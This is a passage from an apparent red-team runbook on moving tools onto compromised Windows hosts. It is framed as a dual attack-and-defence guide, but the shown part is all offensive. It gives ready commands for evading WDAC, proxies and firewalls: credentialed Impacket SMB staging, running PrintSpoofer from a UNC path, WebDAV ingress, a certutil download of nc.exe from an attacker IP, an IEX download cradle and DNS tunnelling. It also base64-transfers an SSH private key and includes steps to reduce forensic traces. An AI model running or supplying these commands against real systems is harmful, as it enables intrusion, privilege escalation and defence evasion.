---
title: "Windows & Linux Infiltration: Tactical File Transfer Methodologies"
aliases:
  - "File Transfer"
  - "Payload Staging & Ingestion"
  - "Egress & Ingress Tool Transfer"
  - "Living Off The Land File Transfer"
tags:
  - offensive-security/file-transfer
  - red-team/payload-staging
  - evasion/lotl-transfer
  - blue-team/detection-engineering
  - purple-team/telemetry-validation
  - mitre/t1105
  - mitre/t1048
  - mitre/t1059.001
  - windows/egress-bypass
color: "#ff0055"
icon: "📦"
flame: "burning-red-inferno"
date_created: 2026-09-26
last_modified: 2026-09-27
status: Master Operations & Defense Runbook
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
summary: "Dual-lens red team offensive staging and blue/purple team detection runbook covering living-off-the-land file ingestion, zero-network base64 pipes, PowerShell download cradle engineering, and Sysmon/Sigma defense telemetry."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[01 - Offensive Security|01 - Offensive Security]] / <span style="color: #ff0055; font-weight: bold;">File Transfer</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: ATTACK_OPS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: TELEMETRY_DEFENSE]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: VALIDATION]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[STAGING_ENGINE // DUAL_LENS_SPEC v5.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // PURPLE_ANALYST</span>
  </div>
  <h1 class="mission-title">TACTICAL <span class="accent-crimson" style="color: #ff0055;">FILE TRANSFER</span> & <span class="accent-cyan">EGRESS BYPASS</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens operational dossier detailing adversary payload ingestion, perimeter egress circumvention, and fileless memory-only staging on the offensive axis, balanced with rigorous kernel telemetry, Sysmon event logging, Sigma detection engineering, and purple team emulation controls on the defensive axis.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">PRIMARY PROTOCOL: <strong style="color: #00f0ff;">SMB (TCP 445) / BASE64 PIPE / PS CRADLES</strong></div>
    <div class="mission-metric">DEFENSE BARRIER: <strong style="color: #ff0055;">WDAC, CONTENT PROXIES, SSL DECRYPTION</strong></div>
    <div class="mission-metric">PURPLE VALIDATION: <strong style="color: #b026ff;">SYSMON 1, 3, 11 // EVENT ID 4104</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">Living-off-the-land tools, air-gapped stream injection, memory-only execution cradles, and egress firewall circumvention.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Audit telemetry, script block forensics, EDR behavioral rules, Sigma detections, and adversarial emulation auditing.</div>
  </div>
</div>

---

# 🔴 SECTION 01: RED TEAM TACTICAL EMULATION & OFFENSIVE EXECUTION

<div class="red-team-section">

<div class="hud-grid" style="margin: 18px 0;">
  <div class="hud-card" style="border-left: 3px solid #ff0055;">
    <div class="hud-label">PRIMARY INGESTION</div>
    <div class="hud-value" style="color: #ff0055; font-size: 13px;">IMPACKET SMB RELAY</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">TCP 445 Outbound // Zero-Agent</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00f0ff;">
    <div class="hud-label">AIR-GAP / NO-NETWORK</div>
    <div class="hud-value" style="color: #00f0ff; font-size: 13px;">BASE64 TTY STREAM</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Socketless Terminal // [IO.File]</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #ffd166;">
    <div class="hud-label">IN-MEMORY STAGING</div>
    <div class="hud-value" style="color: #ffd166; font-size: 13px;">POWERSHELL IEX CRADLE</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">Diskless WebClient Execution</div>
  </div>
  <div class="hud-card" style="border-left: 3px solid #00ff66;">
    <div class="hud-label">DOWNSTREAM GOAL</div>
    <div class="hud-value" style="color: #00ff66; font-size: 13px;">[[Privilege Escalation]]</div>
    <div style="font-size: 10px; color: #627d98; margin-top: 4px;">PrintSpoofer & SeImpersonate</div>
  </div>
</div>

---

## 🎯 Field Engagement Case Study: IIS RCE & Perimeter Egress Bypass

> [!incident] Red Team Engagement Narrative
> **Initial Breach:** Remote Code Execution (RCE) achieved on a production Microsoft IIS Web Server via an unrestricted file upload vulnerability. Initial access secured with a web shell followed by an interactive reverse shell (mapped in [[Types Of Shells]] and [[Initial FootHold]]).

<div class="tactical-pipeline" style="margin: 18px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #ff0055;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">STEP 01 // RCE TO REVERSE SHELL</div>
    <div style="font-weight: 700; color: #ff0055; margin-top: 4px;">Web Shell Escalated</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Low-priv IIS app pool user<br>• Terminal access established</div>
  </div>
  <div class="pipeline-arrow" style="color: #ff0055; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">STEP 02 // DEFENSIVE BLOCK</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">WDAC / AppLocker Active</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• `PowerUp.ps1` execution blocked<br>• Web content filters block GitHub/Dropbox</div>
  </div>
  <div class="pipeline-arrow" style="color: #ffd166; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">STEP 03 // PRIVILEGE DISCOVERY</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">SeImpersonatePrivilege</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Named pipe impersonation open<br>• Requires `PrintSpoofer.exe` binary</div>
  </div>
  <div class="pipeline-arrow" style="color: #00ff66; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00ff66;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">STEP 04 // TRANSPORT PIVOT</div>
    <div style="font-weight: 700; color: #00ff66; margin-top: 4px;">SMB Egress Port 445</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">• Port 21 (FTP) blocked<br>• Impacket `smbserver.py` delivers payload</div>
  </div>
</div>

### Perimeter Obstacle & Evasion Matrix

| Target Security Boundary | Defensive Mechanism | Offensive Failure Mode | Tactical Circumvention Strategy |
| :--- | :--- | :--- | :--- |
| **Endpoint Execution** | App Control Policy (WDAC) | `powershell.exe -File PowerUp.ps1` ➔ Blocked | Manual CLI enumeration & native token query (`whoami /priv`) |
| **Corporate Web Proxy** | Web Content Filter | `certutil.exe` to GitHub/Dropbox ➔ Blocked | Host on attacker-controlled VPS or avoid HTTP entirely |
| **Perimeter Firewall** | Port Egress Filtering | Outbound FTP (TCP Port 21) ➔ Dropped | Probe alternative egress channels (TCP 445, 53, 80, 443) |
| **Transport Layer** | Outbound Allowlist | Direct SMB (TCP Port 445) ➔ **Allowed** | `copy \\10.10.14.X\tools\PrintSpoofer.exe C:\Windows\Temp\` |

---

## 🔬 Advanced Persistent Threat Case Study: The Astaroth Fileless Infiltration

The **Astaroth Campaign** exemplifies advanced state-sponsored adversary operations where payloads execute **filelessly in memory**, avoiding disk writes and evading standard antivirus file-scan triggers.

### End-to-End Astaroth Attack Pipeline (Zero Mermaid)

<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-step" style="border-left: 3px solid #ff0055;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 01 // DELIVERY</div>
    <div style="font-weight: 700; color: #ff0055; margin-top: 4px;">Spear-Phishing LNK</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Victim launches malicious `.LNK` shortcut from archive.</div>
  </div>
  <div class="pipeline-arrow" style="color: #ff0055; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ff8800;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 02 // LOTL PROXY</div>
    <div style="font-weight: 700; color: #ff8800; margin-top: 4px;">WMIC.exe /Format</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">WMIC downloads & executes remote XSL/JavaScript code.</div>
  </div>
  <div class="pipeline-arrow" style="color: #ffd166; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #ffd166;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 03 // BACKGROUND STAGE</div>
    <div style="font-weight: 700; color: #ffd166; margin-top: 4px;">Bitsadmin Tool</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Asynchronously stages Base64 payload blobs in background.</div>
  </div>
  <div class="pipeline-arrow" style="color: #00f0ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00f0ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 04 // LOTL REBUILD</div>
    <div style="font-weight: 700; color: #00f0ff; margin-top: 4px;">Certutil.exe -decode</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Certutil reconstructs obfuscated Base64 into binary DLLs.</div>
  </div>
  <div class="pipeline-arrow" style="color: #b026ff; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #b026ff;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 05 // PROXY EXECUTION</div>
    <div style="font-weight: 700; color: #b026ff; margin-top: 4px;">Regsvr32.exe</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Signed binary proxy bypass loads DLL & decrypts payload.</div>
  </div>
  <div class="pipeline-arrow" style="color: #00ff66; font-size: 18px; align-self: center;">➔</div>
  <div class="pipeline-step" style="border-left: 3px solid #00ff66;">
    <div style="font-size: 10px; color: #4d6980; font-family: var(--font-monospace);">PHASE 06 // INJECTION</div>
    <div style="font-weight: 700; color: #00ff66; margin-top: 4px;">Process Injection</div>
    <div style="font-size: 11px; color: #8faec5; margin-top: 2px;">Final Astaroth binary injected into `Userinit.exe` memory.</div>
  </div>
</div>

<div style="background: rgba(7, 11, 18, 0.95); border: 1px solid rgba(0, 245, 255, 0.3); border-radius: 8px; padding: 14px; margin: 20px 0; box-shadow: 0 0 25px rgba(0, 245, 255, 0.08);">
  <div style="font-family: var(--font-monospace); font-size: 11px; color: #00f0ff; margin-bottom: 8px; font-weight: bold; letter-spacing: 1px;">
    📷 ARCHIVAL SCHEMATIC // ASTAROTH APT CAMPAIGN FLOW
  </div>
  ![[03 - Attachments/Pasted image 20260926194602.png]]
</div>

---

## 🧭 Adversary Decision Matrix: Egress Constraints vs Transport Vector

<div class="decision-matrix" style="margin: 20px 0;">
  <div class="matrix-header" style="background: rgba(10, 16, 30, 0.95); border: 1px solid rgba(0, 245, 255, 0.3); border-radius: 8px 8px 0 0; padding: 12px 16px; font-family: var(--font-monospace); font-size: 12px; font-weight: bold; color: #00f0ff;">
    ⚡ EGRESS RESTRICTION VS INGESTION VECTOR DECISION MATRIX
  </div>
  <table style="width: 100%; border-collapse: collapse; font-family: var(--font-monospace); font-size: 11px;">
    <thead>
      <tr style="background: rgba(0, 245, 255, 0.08); border-bottom: 2px solid rgba(0, 245, 255, 0.3); color: #e0f7f6;">
        <th style="padding: 10px; text-align: left;">PERIMETER CONSTRAINT</th>
        <th style="padding: 10px; text-align: left;">OPTIMAL VECTOR</th>
        <th style="padding: 10px; text-align: left;">ATTACKER STAGER</th>
        <th style="padding: 10px; text-align: left;">TARGET PRIMITIVE</th>
        <th style="padding: 10px; text-align: center;">OPSEC NOISE</th>
      </tr>
    </thead>
    <tbody>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #00ff66; font-weight: bold;">Direct HTTP/S Outbound</td>
        <td style="padding: 10px;">Web Download Cradle</td>
        <td style="padding: 10px;">`python3 -m http.server 80`</td>
        <td style="padding: 10px;">`IEX (New-Object Net.WebClient)`</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166;">Medium (Proxy Log)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #00f0ff; font-weight: bold;">HTTP Web Proxy Filtered</td>
        <td style="padding: 10px;">SMB Share Relay</td>
        <td style="padding: 10px;">`impacket-smbserver tools . -smb2support`</td>
        <td style="padding: 10px;">`copy \\IP\tools\payload.exe`</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">Low (Native SMB)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05);">
        <td style="padding: 10px; color: #ff8800; font-weight: bold;">SSH Credentials Captured</td>
        <td style="padding: 10px;">Encrypted SCP</td>
        <td style="padding: 10px;">`scp file.exe user@target:/tmp`</td>
        <td style="padding: 10px;">OpenSSH Server / SFTP</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">Stealth (Encrypted)</span></td>
      </tr>
      <tr style="border-bottom: 1px solid rgba(255, 255, 255, 0.05); background: rgba(255, 255, 255, 0.02);">
        <td style="padding: 10px; color: #ff0055; font-weight: bold;">Zero Network / Air-Gapped</td>
        <td style="padding: 10px;">Base64 TTY Pipe</td>
        <td style="padding: 10px;">`cat file | base64 -w 0`</td>
        <td style="padding: 10px;">PowerShell `[IO.File]::WriteAllBytes`</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #00ff66;">Zero Net Traffic</span></td>
      </tr>
      <tr>
        <td style="padding: 10px; color: #b026ff; font-weight: bold;">Strict DNS-Only Egress</td>
        <td style="padding: 10px;">DNS TXT Tunneling</td>
        <td style="padding: 10px;">Custom Authoritative DNS Server</td>
        <td style="padding: 10px;">`nslookup -q=txt chunk.c2.domain`</td>
        <td style="padding: 10px; text-align: center;"><span style="color: #ffd166;">Evasive (DNS Logs)</span></td>
      </tr>
    </tbody>
  </table>
</div>

---

## ⚡ Air-Gapped & Zero-Egress Terminal Stream Injection (Base64 Serialization)

When network egress is completely blocked, packet inspection is hostile, or corporate firewalls drop all outbound sockets, transfer raw binaries directly over an **existing interactive terminal session** without opening any auxiliary ports.

> [!red-team] INJECTION_ARCHITECTURE // TERMINAL STREAM SERIALIZATION PIPELINE
> ```text
> ┌─────────────────────────┐               ┌─────────────────────────┐
> │     ATTACK MACHINE      │               │     COMPROMISED HOST    │
> │  (Kali / Pwnbox Linux)  │               │    (Windows MS02 Target)│
> │                         │               │                         │
> │  Binary File (id_rsa)   │               │   Reconstructed Binary  │
> │           │             │               │            ▲            │
> │           ▼             │  Pasted TTY   │            │            │
> │    base64 -w 0 Encode   ├───────────────┼─▶ [Convert]::FromBase64 │
> │   (Raw Stream String)   │  Over Shell   │   [IO.File]::WriteAll   │
> └─────────────────────────┘               └─────────────────────────┘
> ```

### Pre-Transfer Fingerprinting & Continuous String Generation (Attack Box)

> [!red-team] ATTACK_STAGING // AIR-GAPPED BASE64 SERIALIZATION & MD5 AUDIT
> ```bash
> # 1. Calculate authoritative source MD5 checksum
> md5sum id_rsa
> # Output: 4e301756a07ded0a2dd6953abf015278  id_rsa
> 
> # 2. Encode without line breaks (-w 0) to prevent buffer corruption
> cat id_rsa | base64 -w 0; echo
> ```

> [!red-team] PAYLOAD_STREAM // CONTINUOUS BASE64 CRYPTOGRAPHIC STRING
> ```text
> LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFsd0FBQUFkemMyZ3RjbgpOaEFBQUFBd0VBQVFBQUFJRUF6WjE0dzV1NU9laHR5SUJQSkg3Tm9Yai84YXNHRUcxcHpJbmtiN2hIMldRVGpMQWRYZE9kCno3YjJtd0tiSW56VmtTM1BUR3ZseGhDVkRRUmpBYzloQ3k1Q0duWnlLM3U2TjQ3RFhURFY0YUtkcXl0UTFUQXZZUHQwWm8KVWh2bEo5YUgxclgzVHUxM2FRWUNQTVdMc2JOV2tLWFJzSk11dTJONkJoRHVmQThhc0FBQUlRRGJXa3p3MjFwTThBQUFBSApjM05vTFhKellRQUFBSUVBeloxNHc1dTVPZWh0eUlCUEpIN05vWGovOGFzR0VHMXB6SW5rYjdoSDJXUVRqTEFkWGRPZHo3CmIybXdLYkluelZrUzNQVEd2bHhoQ1ZEUVJqQWM5aEN5NUNHblp5SzN1Nk40N0RYVERWNGFLZHF5dFExVEF2WVB0MFpvVWgKdmxKOWFIMXJYM1R1MTNhUVlDUE1XTHNiTldrS1hSc0pNdXUyTjZCaER1ZkE4YXNBQUFBREFRQUJBQUFBZ0NjQ28zRHBVSwpFdCtmWTZjY21JelZhL2NEL1hwTlRsRFZlaktkWVFib0ZPUFc5SjBxaUVoOEpyQWlxeXVlQTNNd1hTWFN3d3BHMkpvOTNPCllVSnNxQXB4NlBxbFF6K3hKNjZEdzl5RWF1RTA5OXpodEtpK0pvMkttVzJzVENkbm92Y3BiK3Q3S2lPcHlwYndFZ0dJWVkKZW9VT2hENVJyY2s5Q3J2TlFBem9BeEFBQUFRUUNGKzBtTXJraklXL09lc3lJRC9JQzJNRGNuNTI0S2NORUZ0NUk5b0ZJMApDcmdYNmNoSlNiVWJsVXFqVEx4NmIyblNmSlVWS3pUMXRCVk1tWEZ4Vit0K0FBQUFRUURzbGZwMnJzVTdtaVMyQnhXWjBNCjY2OEhxblp1SWc3WjVLUnFrK1hqWkdqbHVJMkxjalRKZEd4Z0VBanhuZEJqa0F0MExlOFphbUt5blV2aGU3ekkzL0FBQUEKUVFEZWZPSVFNZnQ0R1NtaERreWJtbG1IQXRkMUdYVitOQTRGNXQ0UExZYzZOYWRIc0JTWDJWN0liaFA1cS9yVm5tVHJRZApaUkVJTW84NzRMUkJrY0FqUlZBQUFBRkhCc1lXbHVkR1Y0ZEVCamVXSmxjbk53WVdObEFRSURCQVVHCi0tLS0tRU5EIE9QRU5TU0ggUFJJVkFURSBLRVktLS0tLQo=
> ```

### On-Target Reconstruction & .NET Memory Deserialization (Target Windows)

> [!red-team] MEMORY_DESERIALIZATION // .NET IO.FILE IN-MEMORY BINARY RECONSTRUCTION
> ```powershell
> # Decode Base64 string directly into binary artifact using .NET I/O
> [IO.File]::WriteAllBytes(
>     "C:\Users\Public\id_rsa", 
>     [Convert]::FromBase64String("LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFsd0FBQUFkemMyZ3RjbgpOaEFBQUFBd0VBQVFBQUFJRUF6WjE0dzV1NU9laHR5SUJQSkg3Tm9Yai84YXNHRUcxcHpJbmtiN2hIMldRVGpMQWRYZE9kCno3YjJtd0tiSW56VmtTM1BUR3ZseGhDVkRRUmpBYzloQ3k1Q0duWnlLM3U2TjQ3RFhURFY0YUtkcXl0UTFUQXZZUHQwWm8KVWh2bEo5YUgxclgzVHUxM2FRWUNQTVdMc2JOV2tLWFJzSk11dTJONkJoRHVmQThhc0FBQUlRRGJXa3p3MjFwTThBQUFBSApjM05vTFhKellRQUFBSUVBeloxNHc1dTVPZWh0eUlCUEpIN05vWGovOGFzR0VHMXB6SW5rYjdoSDJXUVRqTEFkWGRPZHo3CmIybXdLYkluelZrUzNQVEd2bHhoQ1ZEUVJqQWM5aEN5NUNHblp5SzN1Nk40N0RYVERWNGFLZHF5dFExVEF2WVB0MFpvVWgKdmxKOWFIMXJYM1R1MTNhUVlDUE1XTHNiTldrS1hSc0pNdXUyTjZCaER1ZkE4YXNBQUFBREFRQUJBQUFBZ0NjQ28zRHBVSwpFdCtmWTZjY21JelZhL2NEL1hwTlRsRFZlaktkWVFib0ZPUFc5SjBxaUVoOEpyQWlxeXVlQTNNd1hTWFN3d3BHMkpvOTNPCllVSnNxQXB4NlBxbFF6K3hKNjZEdzl5RWF1RTA5OXpodEtpK0pvMkttVzJzVENkbm92Y3BiK3Q3S2lPcHlwYndFZ0dJWVkKZW9VT2hENVJyY2s5Q3J2TlFBem9BeEFBQUFRUUNGKzBtTXJraklXL09lc3lJRC9JQzJNRGNuNTI0S2NORUZ0NUk5b0ZJMApDcmdYNmNoSlNiVWJsVXFqVEx4NmIyblNmSlVWS3pUMXRCVk1tWEZ4Vit0K0FBQUFRUURzbGZwMnJzVTdtaVMyQnhXWjBNCjY2OEhxblp1SWc3WjVLUnFrK1hqWkdqbHVJMkxjalRKZEd4Z0VBanhuZEJqa0F0MExlOFphbUt5blV2aGU3ekkzL0FBQUEKUVFEZWZPSVFNZnQ0R1NtaERreWJtbG1IQXRkMUdYVitOQTRGNXQ0UExZYzZOYWRIc0JTWDJWN0liaFA1cS9yVm5tVHJRZApaUkVJTW84NzRMUkJrY0FqUlZBQUFBRkhCc1lXbHVkR1Y0ZEVCamVXSmxjbk53WVdObEFRSURCQVVHCi0tLS0tRU5EIE9QRU5TU0ggUFJJVkFURSBLRVktLS0tLQo=")
> )
> ```

### Cryptographic Fingerprint Verification

> [!red-team] INTEGRITY_AUDIT // CRYPTOGRAPHIC MD5 HASH AUDIT
> ```powershell
> # Validate hash parity against attack machine
> Get-FileHash -Path "C:\Users\Public\id_rsa" -Algorithm MD5
> ```
> 
> ```text
> Algorithm       Hash                                Path
> ---------       ----                                ----
> MD5             4E301756A07DED0A2DD6953ABF015278    C:\Users\Public\id_rsa
> ```

> [!tip] Shell Constraints & Mitigation Playbook
> * **`cmd.exe` Command-Line Limit:** Windows Command Prompt enforces a strict ceiling of **8,191 characters**. Never paste multi-megabyte Base64 strings into `cmd.exe`.
> * **Web Shell Request Size Limits:** Web servers frequently enforce max POST body limits (1–4 MB). For large binaries, split into chunks using `split -b 3000 payload.b64 chunk_` and append sequentially on target: `echo <chunk> >> C:\temp\b64.txt`.

---

## ⚡ Living-Off-The-Land Windows Stagers: Certutil, BITSAdmin & SMB

### 1. Impacket SMB Server (TCP 445 Relay) & Credentialed Mounting
Utilizes native Windows SMB client capabilities to bypass web proxy SSL inspection:

> [!red-team] LATERAL_INGESTION // IMPACKET SMB2 TCP 445 RELAY HOSTING
> ```bash
> # Attack Box: Host payload staging directory over SMB2 (Anonymous)
> sudo impacket-smbserver tools /opt/payloads -smb2support
> ```

> [!red-team] UNC_EXECUTION // WINDOWS CMD DIRECT UNC MEMORY DETONATION
> ```cmd
> :: Target: Copy binary to disk via anonymous UNC share
> copy \\10.10.14.X\tools\PrintSpoofer.exe C:\Windows\Temp\PrintSpoofer.exe
> 
> :: Target: Execute directly from UNC path (Memory Detonation)
> \\10.10.14.X\tools\PrintSpoofer.exe -i -c cmd
> ```

<!-- HOLOGRAPHIC SMB AUTHENTICATION ERROR & BYPASS PANEL -->
<div class="holo-glass-container holo-red-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(255, 0, 85, 0.35); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #ff0055; font-weight: bold; font-size: 12px; letter-spacing: 0.5px;">⚠️ SECURITY POLICY: MODERN WINDOWS GUEST ACCESS LOCKDOWN</span>
    <span class="holo-badge holo-badge-red">STATUS: GUEST_BLOCKED</span>
  </div>
  <div class="holo-subpanel" style="border-left: 3px solid #ff0055; margin-bottom: 12px;">
    <div style="color: #ff4d79; font-size: 11px; font-weight: bold; margin-bottom: 4px;">SYSTEM ERROR TELEMETRY:</div>
    <div style="font-family: var(--font-monospace, monospace); font-size: 10.5px; color: #a5c5dc; line-height: 1.5;">
      <code>C:\htb&gt; copy \\10.10.14.X\tools\nc.exe C:\Temp\nc.exe<br>
      You can't access this shared folder because your organization's security policies block unauthenticated guest access. These policies help protect your PC from unsafe or malicious devices on the network.</code>
    </div>
  </div>
  <div style="font-size: 11px; color: #00ff66; font-weight: bold; margin-bottom: 6px;">
    ⚡ TACTICAL SOLUTION: AUTHENTICATED SMB CREDENTIAL STAGING &amp; EPHEMERAL DRIVE MAPPING
  </div>
  <div style="font-size: 10.5px; color: #8faec5; line-height: 1.5;">
    Modern Windows builds (Windows 10/11 &amp; Server 2019/2022) reject anonymous guest shares. Supply credentials on the attack stager and mount an authenticated network drive letter:
  </div>
</div>

> [!red-team] AUTHENTICATED_SMB // IMPACKET CREDENTIALED STAGING & DRIVE MOUNT
> ```bash
> # Attack Box: Configure Impacket SMB Server with explicit credentials
> sudo impacket-smbserver tools /opt/payloads -smb2support -user redteam -password Winter2026!
> ```

> [!red-team] DRIVE_MOUNT // WINDOWS TARGET CREDENTIALED SMB MOUNT & PURGE
> ```cmd
> :: Map network drive using authenticated session
> net use z: \\10.10.14.X\tools /user:redteam Winter2026!
> 
> :: Copy payload locally or execute directly
> copy z:\nc.exe C:\Windows\Temp\nc.exe
> 
> :: Delete mapped drive to minimize forensic exposure
> net use z: /delete /yes
> ```

---

### 2. SMB Over HTTP: WebDAV Infiltration & DavWWWRoot Mini-Redirector
When perimeter firewalls aggressively filter outbound SMB (TCP Port 445), the Windows WebClient Mini-Redirector automatically falls back to **WebDAV over HTTP/HTTPS** (TCP Port 80/443).

<!-- HOLOGRAPHIC WEBDAV ARCHITECTURE COMPONENT -->
<div class="holo-glass-container holo-blue-accent holo-grid-bg" style="margin: 18px 0;">
  <div class="holo-shimmer-top"></div>
  <div style="display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 240, 255, 0.3); padding-bottom: 8px; margin-bottom: 12px;">
    <span style="color: #00f0ff; font-weight: bold; font-size: 12px;">🌐 WEBDAV MINI-REDIRECTOR TRANSPORT ARCHITECTURE</span>
    <span class="holo-badge holo-badge-cyan">EGRESS FALLBACK: TCP 445 ➔ TCP 80/443</span>
  </div>
  <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 12px; font-size: 11px;">
    <div class="holo-subpanel">
      <div style="color: #00ff66; font-weight: bold; margin-bottom: 4px;">SPECIAL KEYWORD: DavWWWRoot</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        Instructs Windows Shell & WebClient driver that the UNC request targets the root of the remote WebDAV server without needing an existing subfolder name.
      </div>
    </div>
    <div class="holo-subpanel">
      <div style="color: #ffd700; font-weight: bold; margin-bottom: 4px;">AUTOMATIC FALLBACK PROTOCOL</div>
      <div style="color: #a5c5dc; line-height: 1.5;">
        Windows client first sends TCP 445 SYN. Upon TCP RST/Timeout, the kernel WebClient service initiates HTTP <code>PROPFIND</code> and <code>OPTIONS</code> over port 80.
      </div>
    </div>
  </div>
</div>

#### Attacker Setup: WebDAV Server via WsgiDAV & Cheroot
Deploy an anonymous or authenticated WebDAV server on the attack machine:

> [!red-team] WEBDAV_DEPLOYMENT // PYTHON WSGIDAV HTTP/HTTPS SERVER
> ```bash
> # 1. Install high-performance WebDAV modules
> sudo pip3 install wsgidav cheroot
> 
> # 2. Launch WebDAV server rooted at payload staging directory
> sudo wsgidav --host=0.0.0.0 --port=80 --root=/opt/payloads --auth=anonymous
> ```

#### Target Execution: Directory Enumeration & File Transfer via WebDAV
Ingest payloads or stage files through standard Windows UNC commands directed at `DavWWWRoot`:

> [!red-team] WEBDAV_INGESTION // WINDOWS CLIENT WEBDAV TRANSIT
> ```cmd
> :: Enumerate files on WebDAV root
> dir \\10.10.14.X\DavWWWRoot
> 
> :: Ingest binary through WebDAV HTTP tunnel
> copy \\10.10.14.X\DavWWWRoot\PrintSpoofer.exe C:\Windows\Temp\PrintSpoofer.exe
> 
> :: Optional: Connect to specific shared directory directly
> copy \\10.10.14.X\payloads\nc.exe C:\Windows\Temp\nc.exe
> ```

---

### 3. Certutil Cache Manipulation
Living-off-the-land certificate utility abuse for binary download:

> [!red-team] LOTL_STAGER // CERTUTIL URLCACHE INGRESS & FORENSIC PURGE
> ```cmd
> :: Download remote artifact into temporary cache
> certutil.exe -urlcache -split -f http://10.10.14.X:8000/nc.exe C:\Windows\Temp\nc.exe
> 
